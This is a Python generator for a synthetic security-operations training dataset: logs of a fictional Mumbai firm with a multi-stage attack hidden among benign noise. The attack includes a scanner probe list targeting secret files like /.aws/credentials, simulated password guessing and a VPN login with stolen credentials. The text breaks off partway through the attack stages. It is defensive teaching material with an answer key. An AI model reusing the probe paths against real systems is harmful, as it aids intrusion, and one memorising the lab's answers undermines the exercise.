#!/usr/bin/env python3
"""
ESG SOC Lab - synthetic log dataset generator
=============================================

Creates one day (2026-11-18, IST) of logs for the fictional company
"Sahyadri Components Pvt Ltd" (Mumbai) and hides a multi-stage attack
inside normal business activity.

Log sources written to data/logs/:
  windows_security.json   Windows Security + PowerShell Operational (JSON lines)
  linux_auth.log          Linux auth.log from esg-web01 and meter-gw01 (rsyslog ISO format)
  web_access.log          Apache combined log of the ESG disclosure portal
  firewall.log            Edge firewall traffic + SSL-VPN events (key=value)

An answer key (attack stages, MITRE mapping, IOCs) is written to
data/answer_key/answer_key.json. Do NOT open it before you investigate.

The output is deterministic (fixed random seed), so everyone who runs
the generator gets exactly the same dataset.

All IP addresses outside 10.0.0.0/8 come from the RFC 5737 documentation
ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24): they are not
real hosts.

Usage:  python data/generator/generate_dataset.py
"""
import base64
import json
import os
import random
from datetime import datetime, timedelta, timezone

SEED = 1118
IST = timezone(timedelta(hours=5, minutes=30))
DAY = datetime(2026, 11, 18, 0, 0, 0, tzinfo=IST)

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
LOG_DIR = os.path.join(ROOT, "data", "logs")
KEY_DIR = os.path.join(ROOT, "data", "answer_key")

rnd = random.Random(SEED)

# --------------------------------------------------------------------------
# Environment
# --------------------------------------------------------------------------
DOMAIN = "SAHYADRI"
FS = "FS-ESG01.sahyadri.local"          # ESG file server (Windows Server 2022)
DC = "DC01.sahyadri.local"              # Domain controller
WEB_HOST = "esg-web01"                  # ESG disclosure portal (Ubuntu + Apache)
METER_HOST = "meter-gw01"               # Smart-meter data gateway (Linux)
FW_HOST = "fw-edge01"

USERS = {
    # user          workstation        ip
    "priya.shah":    ("WKS-SUS-01", "10.10.40.101"),
    "ananya.iyer":   ("WKS-SUS-02", "10.10.40.102"),
    "vikram.desai":  ("WKS-SUS-03", "10.10.40.103"),
    "kavita.nair":   ("WKS-SUS-04", "10.10.40.104"),
    "arjun.patil":   ("WKS-SUS-05", "10.10.40.105"),
    "sneha.joshi":   ("WKS-SUS-06", "10.10.40.106"),
    "rahul.mehta":   ("WKS-SUS-07", "10.10.40.107"),
    "farhan.qureshi": ("WKS-SUS-08", "10.10.40.108"),
    "meera.pillai":  ("WKS-SUS-09", "10.10.40.109"),
    "rohan.gupta":   ("WKS-SUS-10", "10.10.40.110"),
}
# Plant / operations staff who only read dashboards on the portal (web + firewall noise)
PLANT_USERS = {"%s.%s" % (f, l): "10.10.50.%d" % (11 + i) for i, (f, l) in enumerate(
    [("deepak", "naik"), ("pooja", "kamat"), ("sanjay", "more"), ("neha", "sawant"), ("imran", "shaikh"),
     ("lata", "jadhav"), ("manoj", "pawar"), ("swati", "kulkarni"), ("ajay", "chavan"), ("ritu", "bhosale"),
     ("kiran", "gaikwad"), ("nilesh", "shinde"), ("prachi", "deshmukh"), ("tushar", "salunkhe"), ("aarti", "mane"),
     ("ganesh", "patole"), ("rekha", "thakur"), ("vivek", "dalvi"), ("sonal", "rane"), ("yogesh", "kadam"),
     ("hemant", "bhatt"), ("shruti", "menon"), ("omkar", "lad"), ("varsha", "parab"), ("rajesh", "nair")])}
IT_ADMIN = ("amit.verma", "WKS-IT-01", "10.10.40.50")
OT_ENGINEER = ("suresh.rao", "WKS-OT-01", "10.10.40.60")
QUALYS_SCANNER = "10.10.5.50"       # internal authorised vulnerability scanner
BACKUP_SERVER = "10.10.10.30"       # backup server (svc_esgbackup)
METER_HEADEND = "10.10.30.10"       # smart-meter head-end system
FS_IP = "10.10.10.21"
DC_IP = "10.10.10.5"
WEB_IP = "10.10.20.15"
METER_IP = "10.10.30.5"

# External (documentation ranges only)
ATTACKER_IP = "203.0.113.66"        # attacker egress (geo: NL)
ATTACKER_C2 = "198.51.100.23"       # attacker staging / exfil server
ATTACKER_WKS = "DESKTOP-7Q3K1LM"
ATTACKER_VPN_IP = "10.10.99.23"
PRIYA_HOME = "192.0.2.14"           # IN (Mumbai) - works from home in evening
AUDITOR_IP = "192.0.2.140"          # IN (Pune) - external ESG assurance auditor
KAVITA_SG = "198.51.100.77"         # SG - Kavita travelling (not pre-registered)
CLOUD_BACKUP = "192.0.2.200"        # approved cloud backup provider
ONEDRIVE = "192.0.2.150"            # approved SaaS storage
BENIGN_WEB_DST = ["192.0.2.%d" % i for i in range(20, 60)] + \
                 ["198.51.100.%d" % i for i in range(100, 140)]

ESG_DOCS = ["brsr-fy26-draft-v%d" % i for i in range(1, 9)] + \
           ["scope3-inventory-%s" % m for m in ("apr", "may", "jun", "jul", "aug", "sep", "oct")] + \
           ["water-audit-plant%d" % i for i in range(1, 6)] + \
           ["tcfd-scenario-%d" % i for i in range(1, 6)] + \
           ["supplier-esg-score-%02d" % i for i in range(1, 16)] + \
           ["energy-meter-summary-w%02d" % i for i in range(30, 47)]

UA_BROWSER = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36 Edg/130.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:132.0) Gecko/20100101 Firefox/132.0",
]
UA_ATTACK_SCAN = "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))"
UA_ATTACK_BRUTE = "python-requests/2.31.0"
UA_ATTACK_BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
UA_QUALYS = "Mozilla/5.0 (compatible; Qualys Vulnerability Scanner)"
UA_BACKUP = "esg-backup-agent/2.4"

win, lin, web, fw = [], [], [], []   # (datetime, line) tuples


def t(h, m, s=0):
    return DAY + timedelta(hours=h, minutes=m, seconds=s)


def jitter(dt, max_s):
    return dt + timedelta(seconds=rnd.randint(0, max_s))


def iso(dt):
    return dt.isoformat(timespec="seconds")


# --------------------------------------------------------------------------
# Emitters
# --------------------------------------------------------------------------
_record = [500000]


def win_event(dt, code, computer, **fields):
    _record[0] += rnd.randint(1, 40)
    channel = "Microsoft-Windows-PowerShell/Operational" if code == 4104 else "Security"
    ev = {"TimeCreated": iso(dt), "EventCode": code, "Channel": channel,
          "Computer": computer, "EventRecordID": _record[0]}
    ev.update(fields)
    win.append((dt, json.dumps(ev)))


def logon(dt, computer, user, ltype, ip, wks, domain=DOMAIN):
    win_event(dt, 4624, computer, TargetUserName=user, TargetDomainName=domain,
              LogonType=ltype, IpAddress=ip, WorkstationName=wks,
              LogonProcessName="User32" if ltype in (2, 10) else "NtLmSsp",
              AuthenticationPackageName="Negotiate")


def logon_fail(dt, computer, user, ltype, ip, wks, sub="0xC000006A"):
    win_event(dt, 4625, computer, TargetUserName=user, TargetDomainName=DOMAIN,
              LogonType=ltype, IpAddress=ip, WorkstationName=wks,
              Status="0xC000006D", SubStatus=sub,
              FailureReason="Unknown user name or bad password.")


def proc(dt, computer, user, image, cmd, parent):
    win_event(dt, 4688, computer, SubjectUserName=user, SubjectDomainName=DOMAIN,
              NewProcessName=image, CommandLine=cmd, ParentProcessName=parent)


def scriptblock(dt, computer, user, text):
    win_event(dt, 4104, computer, SubjectUserName=user, ScriptBlockId=str(rnd.getrandbits(64)),
              ScriptBlockText=text, Path="")


def lin_line(dt, host, prog, msg):
    lin.append((dt, "%s %s %s: %s" % (iso(dt), host, prog, msg)))


def sshd(dt, host, msg):
    lin_line(dt, host, "sshd[%d]" % rnd.randint(1000, 39999), msg)


def sudo(dt, host, user, cmd, pwd="/home"):
    lin_line(dt, host, "sudo", "%8s : TTY=pts/%d ; PWD=%s/%s ; USER=root ; COMMAND=%s"
             % (user, rnd.randint(0, 3), pwd, user, cmd))


def web_line(dt, ip, user, method, uri, status, nbytes, ua, referer="-"):
    ts = dt.strftime("%d/%b/%Y:%H:%M:%S %z")
    web.append((dt, '%s - %s [%s] "%s %s HTTP/1.1" %d %d "%s" "%s"'
                % (ip, user or "-", ts, method, uri, status, nbytes, referer, ua)))


def fw_traffic(dt, src, dst, dport, bytes_out, bytes_in, action="allow", proto="tcp",
               app="ssl", rule="OUT-HTTPS", zsrc="USERS", zdst="WAN", duration=None):
    duration = duration if duration is not None else rnd.randint(1, 120)
    fw.append((dt, "%s %s type=traffic action=%s proto=%s src=%s sport=%d dst=%s dport=%d "
               "bytes_out=%d bytes_in=%d duration=%d rule=%s zone_src=%s zone_dst=%s app=%s"
               % (iso(dt), FW_HOST, action, proto, src, rnd.randint(49152, 65535), dst, dport,
                  bytes_out, bytes_in, duration, rule, zsrc, zdst, app)))


def fw_vpn(dt, event, user, src, country, assigned, result="success"):
    fw.append((dt, "%s %s type=vpn event=%s result=%s user=%s src=%s src_country=%s "
               "assigned_ip=%s client=SSLVPN-6.2"
               % (iso(dt), FW_HOST, event, result, user, src, country, assigned)))


def b64ps(s):
    return base64.b64encode(s.encode("utf-16-le")).decode()


# --------------------------------------------------------------------------
# NORMAL ACTIVITY
# --------------------------------------------------------------------------
def normal_windows():
    common_apps = [
        (r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", "EXCEL.EXE"),
        (r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE", "WINWORD.EXE"),
        (r"C:\Program Files\Google\Chrome\Application\chrome.exe", "chrome.exe"),
        (r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE", "OUTLOOK.EXE"),
        (r"C:\Windows\System32\notepad.exe", "notepad.exe"),
        (r"C:\Program Files\Microsoft\Teams\ms-teams.exe", "ms-teams.exe"),
    ]
    all_users = dict(USERS)
    all_users[IT_ADMIN[0]] = IT_ADMIN[1:]
    all_users[OT_ENGINEER[0]] = OT_ENGINEER[1:]
    for user, (wks, ip) in all_users.items():
        comp = "%s.sahyadri.local" % wks
        start = jitter(t(9, 0), 50 * 60)
        # occasional fat-finger password (1-3 failures)
        if rnd.random() < 0.4:
            for i in range(rnd.randint(1, 3)):
                logon_fail(start - timedelta(seconds=30 - i * 7), comp, user, 2, "127.0.0.1", wks)
        logon(start, comp, user, 2, "127.0.0.1", wks)
        logon(start + timedelta(seconds=3), DC, user, 3, ip, wks)
        proc(start + timedelta(seconds=20), comp, user, r"C:\Windows\explorer.exe",
             r"C:\Windows\Explorer.EXE", r"C:\Windows\System32\userinit.exe")
        # file share access to FS-ESG01 throughout the day
        cur = start + timedelta(minutes=5)
        end = jitter(t(18, 0), 90 * 60)
        while cur < end:
            logon(cur, FS, user, 3, ip, wks)
            win_event(cur + timedelta(seconds=rnd.randint(30, 600)), 4634, FS,
                      TargetUserName=user, TargetDomainName=DOMAIN, LogonType=3)
            img, name = rnd.choice(common_apps)
            proc(cur + timedelta(seconds=rnd.randint(1, 60)), comp, user, img,
                 '"%s"' % img, r"C:\Windows\explorer.exe")
            cur += timedelta(minutes=rnd.randint(12, 45))
        win_event(end, 4634, comp, TargetUserName=user, TargetDomainName=DOMAIN, LogonType=2)

    # Domain controller: Kerberos + network logons for everyone (plant staff included)
    everyone = {u: v[1] for u, v in all_users.items()}
    everyone.update(PLANT_USERS)
    for user, ip in everyone.items():
        cur = jitter(t(8, 0), 2 * 3600)
        end = jitter(t(18, 0), 2 * 3600)
        win_event(cur, 4768, DC, TargetUserName=user, TargetDomainName=DOMAIN, IpAddress="::ffff:" + ip,
                  Status="0x0", TicketEncryptionType="0x12")
        while cur < end:
            svc = rnd.choice(["cifs/FS-ESG01", "http/esg-web01", "ldap/DC01", "cifs/DC01"])
            win_event(cur, 4769, DC, TargetUserName=user + "@SAHYADRI.LOCAL", ServiceName=svc,
                      IpAddress="::ffff:" + ip, Status="0x0", TicketEncryptionType="0x12")
            logon(cur + timedelta(seconds=1), DC, user, 3, ip, "")
            cur += timedelta(minutes=rnd.randint(10, 40))

    # Vikram: caps-lock day, 6 failures in 2 minutes (naive brute-force rule FP)
    for i in range(6):
        logon_fail(t(9, 12, 5 + i * 17), "WKS-SUS-03.sahyadri.local", "vikram.desai", 2,
                   "127.0.0.1", "WKS-SUS-03")

    # SCCM hourly compliance check: encoded PowerShell from CcmExec (benign, noisy)
    sccm_hosts = [FS, DC] + ["%s.sahyadri.local" % v[0] for v in list(USERS.values())[:4]]
    sccm_script = "Get-WmiObject -Class Win32_QuickFixEngineering | Select-Object HotFixID,InstalledOn"
    for h in range(0, 24, 1):
        for host in sccm_hosts:
            dt = jitter(t(h, 5), 600)
            proc(dt, host, "SYSTEM", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                 "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand " + b64ps(sccm_script),
                 r"C:\Windows\CCM\CcmExec.exe")
            scriptblock(dt + timedelta(seconds=1), host, "SYSTEM", sccm_script)

    # IT admin legit admin work
    adm, adm_wks, adm_ip = IT_ADMIN
    for hh, mm, script in [(10, 15, "Get-Service -ComputerName FS-ESG01 | Where-Object Status -eq 'Stopped'"),
                           (13, 40, "Get-ChildItem \\\\FS-ESG01\\ESG$ -Recurse | Measure-Object -Property Length -Sum"),
                           (16, 5, "Get-EventLog -LogName System -Newest 50 -ComputerName FS-ESG01")]:
        dt = t(hh, mm, rnd.randint(0, 59))
        proc(dt, "WKS-IT-01.sahyadri.local", adm,
             r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe",
             r"C:\Windows\explorer.exe")
        scriptblock(dt + timedelta(seconds=4), "WKS-IT-01.sahyadri.local", adm, script)
    # IT admin RDP to file server (normal maintenance)
    logon(t(14, 2, 11), FS, adm, 10, adm_ip, adm_wks)
    win_event(t(14, 2, 11), 4672, FS, SubjectUserName=adm, SubjectDomainName=DOMAIN,
              PrivilegeList="SeBackupPrivilege SeRestorePrivilege SeDebugPrivilege")
    # Legit new joiner: account created + added to ESG-Readers (non privileged)
    win_event(t(12, 15, 22), 4720, DC, SubjectUserName=adm, SubjectDomainName=DOMAIN,
              TargetUserName="nikhil.bose", TargetDomainName=DOMAIN)
    win_event(t(12, 15, 48), 4728, DC, SubjectUserName=adm, SubjectDomainName=DOMAIN,
              GroupName="ESG-Readers", MemberName="nikhil.bose", TargetUserName="ESG-Readers")
    # Service account logons (backup)
    for h in (1, 13):
        logon(t(h, 30, 2), FS, "svc_esgbackup", 3, BACKUP_SERVER, "BKP-SRV01")
        win_event(t(h, 30, 2), 4672, FS, SubjectUserName="svc_esgbackup", SubjectDomainName=DOMAIN,
                  PrivilegeList="SeBackupPrivilege SeRestorePrivilege")


def normal_linux():
    # cron on both linux hosts every 10 min
    for host in (WEB_HOST, METER_HOST):
        for m in range(0, 24 * 60, 10):
            dt = DAY + timedelta(minutes=m, seconds=1)
            lin_line(dt, host, "CRON[%d]" % rnd.randint(1000, 30000),
                     "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
            lin_line(dt + timedelta(seconds=1), host, "CRON[%d]" % rnd.randint(1000, 30000),
                     "pam_unix(cron:session): session closed for user root")
    # head-end collector pulls meter data every 15 min with a key
    for m in range(0, 24 * 60, 15):
        dt = DAY + timedelta(minutes=m, seconds=rnd.randint(3, 9))
        sshd(dt, METER_HOST, "Accepted publickey for meteradmin from %s port %d ssh2: ED25519 SHA256:mT3kq9headendKEY"
             % (METER_HEADEND, rnd.randint(40000, 60000)))
        lin_line(dt, METER_HOST, "sshd[%d]" % rnd.randint(1000, 30000),
                 "pam_unix(sshd:session): session opened for user meteradmin(uid=1002) by (uid=0)")
        lin_line(dt + timedelta(seconds=rnd.randint(5, 25)), METER_HOST, "sshd[%d]" % rnd.randint(1000, 30000),
                 "pam_unix(sshd:session): session closed for user meteradmin")
    # IT admin on esg-web01
    adm_ip = IT_ADMIN[2]
    for hh, mm, cmd in [(9, 41, "/usr/bin/systemctl reload apache2"),
                        (9, 43, "/usr/bin/tail -n 200 /var/log/apache2/error.log"),
                        (15, 12, "/usr/bin/apt-get update"),
                        (15, 14, "/usr/bin/apt-get -y upgrade openssl")]:
        dt = t(hh, mm, rnd.randint(0, 50))
        if (hh, mm) in ((9, 41), (15, 12)):
            sshd(dt - timedelta(seconds=40), WEB_HOST,
                 "Accepted publickey for amit.verma from %s port %d ssh2: RSA SHA256:aV3rmaKEY" % (adm_ip, rnd.randint(40000, 60000)))
        sudo(dt, WEB_HOST, "amit.verma", cmd)
    # OT engineer on meter gateway with 3 typos (naive SSH brute-force FP)
    ot_ip = OT_ENGINEER[2]
    for i in range(3):
        sshd(t(9, 32, 4 + i * 9), METER_HOST,
             "Failed password for suresh.rao from %s port %d ssh2" % (ot_ip, rnd.randint(40000, 60000)))
    sshd(t(9, 32, 40), METER_HOST, "Accepted password for suresh.rao from %s port 51877 ssh2" % ot_ip)
    for mm, cmd in [(33, "/usr/bin/systemctl status meterd"), (35, "/usr/bin/journalctl -u meterd -n 100"),
                    (41, "/usr/bin/systemctl restart meterd")]:
        sudo(t(9, mm, rnd.randint(0, 59)), METER_HOST, "suresh.rao", cmd)
    sshd(t(16, 20, 5), METER_HOST, "Accepted password for suresh.rao from %s port 52011 ssh2" % ot_ip)
    sudo(t(16, 21, 30), METER_HOST, "suresh.rao", "/usr/bin/systemctl status meterd")


def normal_web():
    ref = "https://esg.sahyadri.example/dashboard"
    pages = ["/dashboard", "/disclosures", "/metrics/energy", "/metrics/water", "/metrics/emissions",
             "/suppliers", "/static/app.js", "/static/style.css", "/api/v1/metrics?site=plant1",
             "/api/v1/metrics?site=plant2", "/api/v1/disclosures", "/favicon.ico"]
    for user, (wks, ip) in USERS.items():
        start = jitter(t(9, 10), 3600)
        # occasional mistyped password
        for i in range(rnd.choice([0, 0, 0, 1, 2])):
            web_line(start - timedelta(seconds=20 - i * 6), ip, user, "POST", "/login", 401, 512, rnd.choice(UA_BROWSER))
        web_line(start, ip, user, "POST", "/login", 302, 640, rnd.choice(UA_BROWSER))
        ua = rnd.choice(UA_BROWSER)
        cur = start
        end = jitter(t(18, 30), 3600)
        while cur < end:
            for _ in range(rnd.randint(2, 6)):
                p = rnd.choice(pages)
                status = 404 if p == "/favicon.ico" else 200
                web_line(cur, ip, user, "GET", p, status, rnd.randint(800, 60000), ua, ref)
                cur += timedelta(seconds=rnd.randint(1, 20))
            if rnd.random() < 0.25:   # normal document download (0.5 - 8 MB)
                d = rnd.choice(ESG_DOCS)
                web_line(cur, ip, user, "GET", "/api/v1/disclosures/%s/download" % d, 200,
                         rnd.randint(500_000, 8_000_000), ua, ref)
            cur += timedelta(minutes=rnd.randint(2, 9))
    # Plant staff: dashboards/metrics only, a few times a day
    plant_pages = ["/dashboard", "/metrics/energy", "/metrics/water", "/static/app.js", "/static/style.css",
                   "/api/v1/metrics?site=plant1", "/api/v1/metrics?site=plant2", "/api/v1/metrics?site=plant3"]
    for user, ip in PLANT_USERS.items():
        ua = rnd.choice(UA_BROWSER)
        for visit in range(rnd.randint(3, 7)):
            cur = jitter(t(7, 0), 13 * 3600)
            if visit == 0 and rnd.random() < 0.3:
                web_line(cur - timedelta(seconds=15), ip, user, "POST", "/login", 401, 512, ua)
            web_line(cur, ip, user, "POST", "/login", 302, 640, ua)
            for _ in range(rnd.randint(8, 30)):
                cur += timedelta(seconds=rnd.randint(2, 40))
                web_line(cur, ip, user, "GET", rnd.choice(plant_pages), 200, rnd.randint(900, 45000), ua, ref)
    # Sneha forgot password after reset: 6 failures (naive web brute-force FP)
    for i in range(6):
        web_line(t(9, 47, 3 + i * 21), USERS["sneha.joshi"][1], "sneha.joshi", "POST", "/login", 401, 512, UA_BROWSER[0])
    web_line(t(9, 50, 12), USERS["sneha.joshi"][1], "sneha.joshi", "POST", "/reset-password", 200, 880, UA_BROWSER[0])
    web_line(t(9, 52, 40), USERS["sneha.joshi"][1], "sneha.joshi", "POST", "/login", 302, 640, UA_BROWSER[0])

    # Priya from home in the evening (IN, known)
    web_line(t(20, 14, 9), PRIYA_HOME, "priya.shah", "POST", "/login", 302, 640, UA_BROWSER[0])
    for i in range(25):
        web_line(t(20, 15, i * 7), PRIYA_HOME, "priya.shah", "GET", rnd.choice(pages), 200, rnd.randint(800, 40000), UA_BROWSER[0], ref)
    # External ESG assurance auditor (IN, known) - 10 docs, ~40 MB  (naive download FP)
    web_line(t(14, 2, 31), AUDITOR_IP, "auditor.ext1", "POST", "/login", 302, 640, UA_BROWSER[2])
    for i, d in enumerate(rnd.sample(ESG_DOCS, 10)):
        web_line(t(14, 5 + i * 3, rnd.randint(0, 59)), AUDITOR_IP, "auditor.ext1", "GET",
                 "/api/v1/disclosures/%s/download" % d, 200, rnd.randint(3_500_000, 4_500_000), UA_BROWSER[2], ref)
    # Nightly backup export of all documents (allow-listed service)
    cur = t(1, 30, 5)
    web_line(cur, BACKUP_SERVER, "svc_esgbackup", "POST", "/login", 302, 640, UA_BACKUP)
    for d in ESG_DOCS:
        cur += timedelta(seconds=rnd.randint(4, 9))
        web_line(cur, BACKUP_SERVER, "svc_esgbackup", "GET", "/api/v1/disclosures/%s/download" % d, 200,
                 rnd.randint(4_000_000, 12_000_000), UA_BACKUP)
    # Authorised internal Qualys scan (allow-listed)
    cur = t(2, 10, 0)
    probes = ["/admin", "/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/server-status",
              "/api/v1/users", "/backup.zip", "/config.php", "/actuator/health", "/cgi-bin/test.cgi",
              "/console", "/debug", "/swagger.json", "/.DS_Store", "/web.config", "/login.aspx",
              "/xmlrpc.php", "/robots.txt", "/sitemap.xml", "/etc/passwd", "/api/v1/admin/export"]
    for i in range(900):
        cur += timedelta(milliseconds=rnd.randint(300, 1500))
        p = rnd.choice(probes) + ("" if rnd.random() < 0.5 else "?id=%d" % rnd.randint(1, 999))
        web_line(cur, QUALYS_SCANNER, None, rnd.choice(["GET", "GET", "HEAD", "POST"]), p,
                 rnd.choice([404, 404, 404, 403, 401, 200]), rnd.randint(200, 3000), UA_QUALYS)


def normal_firewall():
    all_ips = [v[1] for v in USERS.values()] + [IT_ADMIN[2], OT_ENGINEER[2]] + list(PLANT_USERS.values())
    for ip in all_ips:
        cur = jitter(t(9, 0), 3600)
        end = jitter(t(18, 30), 3600)
        while cur < end:
            dst = rnd.choice(BENIGN_WEB_DST)
            fw_traffic(cur, ip, dst, rnd.choice([443, 443, 443, 80]), rnd.randint(800, 90_000),
                       rnd.randint(5_000, 2_500_000))
            cur += timedelta(seconds=rnd.randint(20, 240))
        # internal: workstation -> file server SMB / web portal
        for _ in range(rnd.randint(10, 25)):
            dt = jitter(t(9, 30), 8 * 3600)
            fw_traffic(dt, ip, FS_IP, 445, rnd.randint(2_000, 400_000), rnd.randint(2_000, 9_000_000),
                       app="smb", rule="INT-SMB", zdst="SERVERS")
    # inbound to ESG portal from internet users (priya, auditor)
    for src, h, m in [(PRIYA_HOME, 20, 14), (AUDITOR_IP, 14, 2)]:
        fw_traffic(t(h, m, 5), src, WEB_IP, 443, 30_000, 45_000_000 if src == AUDITOR_IP else 900_000,
                   rule="IN-DMZ-HTTPS", zsrc="WAN", zdst="DMZ")
    # Nightly cloud backup: 6 GB to approved provider (allow-listed; naive exfil FP)
    for i in range(6):
        fw_traffic(t(2, 0 + i * 2, 10), BACKUP_SERVER, CLOUD_BACKUP, 443, 1_050_000_000 + rnd.randint(0, 9_000_000),
                   rnd.randint(200_000, 900_000), duration=115, rule="OUT-BACKUP", zsrc="SERVERS")
    # Priya uploads a 150 MB deck to approved SaaS (allow-listed)
    fw_traffic(t(16, 40, 2), USERS["priya.shah"][1], ONEDRIVE, 443, 157_286_400, 900_000, duration=95)
    # meter head-end SSH to gateway
    for m in range(0, 24 * 60, 15):
        fw_traffic(DAY + timedelta(minutes=m, seconds=3), METER_HEADEND, METER_IP, 22,
                   rnd.randint(4_000, 9_000), rnd.randint(1_000_000, 3_000_000), app="ssh",
                   rule="OT-SSH", zsrc="OT", zdst="OT")
    # VPN: priya evening (IN), kavita travelling (SG - not pre-registered)
    fw_vpn(t(20, 12, 44), "login", "priya.shah", PRIYA_HOME, "IN", "10.10.99.11")
    fw_vpn(t(21, 40, 10), "logout", "priya.shah", PRIYA_HOME, "IN", "10.10.99.11")
    fw_vpn(t(15, 40, 22), "login", "kavita.nair", KAVITA_SG, "SG", "10.10.99.14")
    fw_vpn(t(17, 5, 51), "logout", "kavita.nair", KAVITA_SG, "SG", "10.10.99.14")
    fw_vpn(t(8, 55, 2), "login", "amit.verma", "192.0.2.61", "IN", "10.10.99.5")
    fw_vpn(t(9, 20, 30), "logout", "amit.verma", "192.0.2.61", "IN", "10.10.99.5")
    # a few denied random internet scans at the edge (normal background)
    for _ in range(120):
        dt = DAY + timedelta(seconds=rnd.randint(0, 86399))
        fw_traffic(dt, "192.0.2.%d" % rnd.randint(200, 250), WEB_IP, rnd.choice([22, 3389, 23, 445, 8080]),
                   60, 0, action="deny", app="unknown", rule="DEFAULT-DENY", zsrc="WAN", zdst="DMZ", duration=0)


# --------------------------------------------------------------------------
# THE ATTACK
# --------------------------------------------------------------------------
STAGES = []


def stage(sid, name, start, end, tactic, techniques, expected_rules, sources, detail):
    STAGES.append({"stage": sid, "name": name, "start": iso(start), "end": iso(end),
                   "tactic": tactic, "techniques": techniques, "expected_rules": expected_rules,
                   "log_sources": sources, "detail": detail})


def attack():
    ref = "https://esg.sahyadri.example/dashboard"
    # ---- S1 Recon: vulnerability scan of ESG portal ----------------------
    s = t(10, 2, 11)
    cur = s
    probes = ["/admin", "/.env", "/.git/config", "/wp-login.php", "/phpmyadmin/", "/server-status",
              "/api/v1/users", "/backup.zip", "/config.php", "/actuator/env", "/cgi-bin/luci",
              "/console", "/debug/pprof", "/swagger.json", "/api/v1/docs", "/web.config",
              "/login", "/api/v1/disclosures", "/api/v1/reports/export", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
              "/.aws/credentials", "/server-info", "/jenkins/login", "/owa/", "/remote/login"]
    n = 0
    while n < 260:
        cur += timedelta(milliseconds=rnd.randint(500, 1500))
        p = rnd.choice(probes)
        status = 200 if p in ("/login", "/api/v1/docs", "/swagger.json") else rnd.choice([404, 404, 404, 403])
        web_line(cur, ATTACKER_IP, None, "GET", p, status, rnd.randint(150, 4000), UA_ATTACK_SCAN)
        n += 1
    fw_traffic(s, ATTACKER_IP, WEB_IP, 443, 410_000, 820_000, rule="IN-DMZ-HTTPS", zsrc="WAN", zdst="DMZ", duration=277)
    stage("S1", "Reconnaissance - automated vulnerability scan of the ESG disclosure portal",
          s, cur, "Reconnaissance", ["T1595.002"], ["ESG-R02"], ["web"],
          "260 probe requests (Nuclei user agent) from %s; /swagger.json and /api/v1/docs exposed" % ATTACKER_IP)

    # ---- S2 Brute force + valid account ---------------------------------
    s = t(10, 21, 5)
    cur = s
    for i in range(142):
        web_line(cur, ATTACKER_IP, "rahul.mehta", "POST", "/login", 401, 512, UA_ATTACK_BRUTE)
        cur += timedelta(milliseconds=rnd.randint(2600, 4400))
    success = t(10, 29, 41)
    web_line(success, ATTACKER_IP, "rahul.mehta", "POST", "/login", 302, 640, UA_ATTACK_BRUTE)
    fw_traffic(s, ATTACKER_IP, WEB_IP, 443, 160_000, 95_000, rule="IN-DMZ-HTTPS", zsrc="WAN", zdst="DMZ", duration=516)
    stage("S2", "Credential access - password guessing against the portal login, then login as rahul.mehta",
          s, success, "Credential Access / Initial Access", ["T1110.001", "T1078"], ["ESG-R01", "ESG-R06"], ["web"],
          "142 failed POST /login for rahul.mehta, success at 10:29:41 from %s (NL)" % ATTACKER_IP)

    # ---- S3 Collection: bulk download of ESG drafts ----------------------
    s = t(10, 31, 20)
    cur = s
    docs = rnd.sample(ESG_DOCS, 37)
    total = 0
    web_line(cur, ATTACKER_IP, "rahul.mehta", "GET", "/disclosures", 200, 24000, UA_ATTACK_BROWSER, ref)
    for d in docs:
        cur += timedelta(seconds=rnd.randint(12, 25))
        b = rnd.randint(4_200_000, 6_300_000)
        total += b
        web_line(cur, ATTACKER_IP, "rahul.mehta", "GET", "/api/v1/disclosures/%s/download" % d, 200, b, UA_ATTACK_BROWSER, ref)
    cur = t(10, 44, 55)
    b = 21_400_000
    total += b
    web_line(cur, ATTACKER_IP, "rahul.mehta", "GET", "/api/v1/reports/export?format=xlsx&scope=all", 200, b, UA_ATTACK_BROWSER, ref)
    fw_traffic(s, ATTACKER_IP, WEB_IP, 443, 350_000, total + 1_200_000, rule="IN-DMZ-HTTPS", zsrc="WAN", zdst="DMZ", duration=815)
    stage("S3", "Collection - bulk download of ESG disclosure drafts through the portal",
          s, cur, "Collection", ["T1213"], ["ESG-R03"], ["web"],
          "37 draft documents + full report export, %.1f MB, as rahul.mehta" % (total / 1048576))

    # ---- S4 VPN with stolen creds + RDP password guessing + RDP login ----
    vpn_t = t(10, 46, 10)
    fw_vpn(vpn_t, "login", "rahul.mehta", ATTACKER_IP, "NL", ATTACKER_VPN_IP)
    stage("S4", "Initial access - SSL-VPN login with the stolen rahul.mehta password from a new country",
          vpn_t, vpn_t, "Initial Access", ["T1133", "T1078"], ["ESG-R06"], ["firewall"],
          "VPN login from %s (NL), assigned %s; user has never used VPN" % (ATTACKER_IP, ATTACKER_VPN_IP))
    s = t(10, 47, 2)
    cur = s
    for i in range(14):
        logon_fail(cur, FS, "Administrator", 10, ATTACKER_VPN_IP, ATTACKER_WKS)
        fw_traffic(cur, ATTACKER_VPN_IP, FS_IP, 3389, 3_000, 4_000, app="rdp", rule="VPN-RDP", zsrc="VPN", zdst="SERVERS", duration=2)
        cur += timedelta(seconds=rnd.randint(8, 13))
    rdp_t = t(10, 52, 13)
    logon(rdp_t, FS, "rahul.mehta", 10, ATTACKER_VPN_IP, ATTACKER_WKS)
